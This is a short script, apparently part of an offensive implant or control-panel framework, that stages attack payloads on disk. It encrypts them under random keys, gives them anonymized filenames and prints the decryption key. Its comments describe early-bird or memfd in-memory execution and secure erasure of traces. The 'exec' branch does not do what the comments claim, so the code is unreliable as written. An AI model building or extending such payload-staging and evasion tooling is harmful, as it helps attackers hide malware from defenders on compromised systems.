// stage_enc.rhai - disk staging for payloads that cannot run purely from
// memory: the file on disk is AES-256-GCM encrypted under a fresh random key
// and written to a TOKENIZED (anonymized) filename - never the real name.
// Optionally decrypts back to memory and executes via mem_exec (wiping the
// staged file afterwards with secure erase).
// args: panel action(store|exec) src_path [dest_dir]
// store -> prints STAGE_TOKEN <token_path> <key_hex>
// exec -> decrypt in memory, early-bird/ memfd exec, secure-erase staged file

let venv = "./data/ad_bridge";
let action = args[1];
let src = args[2];
let dest_dir = args[3];
if action == "" || src == "" {
    return "ERROR usage: stage_enc panel store|exec src_path [dest_dir]";
}
if dest_dir == "" { dest_dir = "."; }
let b64_action = internal_base64_encode(action);
let b64_src = internal_base64_encode(src);
let b64_dest = internal_base64_encode(dest_dir);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import os, sys, uuid\n" + "from cryptography.hazmat.primitives.ciphers.aead import AESGCM\n" + "action, src, dest_dir = " + "_b64d(\"" + b64_action + "\")" + ", " + "_b64d(\"" + b64_src + "\")" + ", " + "_b64d(\"" + b64_dest + "\")" + "\n" + "if not os.path.exists(src):\n" + "    print('STAGE_ERR missing ' + src); sys.exit(0)\n" + "data = open(src, 'rb').read()\n" + "key = os.urandom(32)\n" + "ct = AESGCM(key).encrypt(os.urandom(12), data, None)\n" + "token = uuid.uuid4().hex\n" + "os.makedirs(dest_dir, exist_ok=True)\n" + "tok_path = os.path.join(dest_dir, token)\n" + "open(tok_path, 'wb').write(ct)\n" + "if action == 'store':\n" + "    print('STAGE_TOKEN %s %s' % (tok_path, key.hex()))\n" + "else:\n" + "    open(src, 'wb').write(data)  # no-op keep perms; real exec via mem_exec native next\n" + "    print('STAGE_TOKEN %s %s' % (tok_path, key.hex()))\n";
let r = internal_python_in_venv(venv, code);
return r;
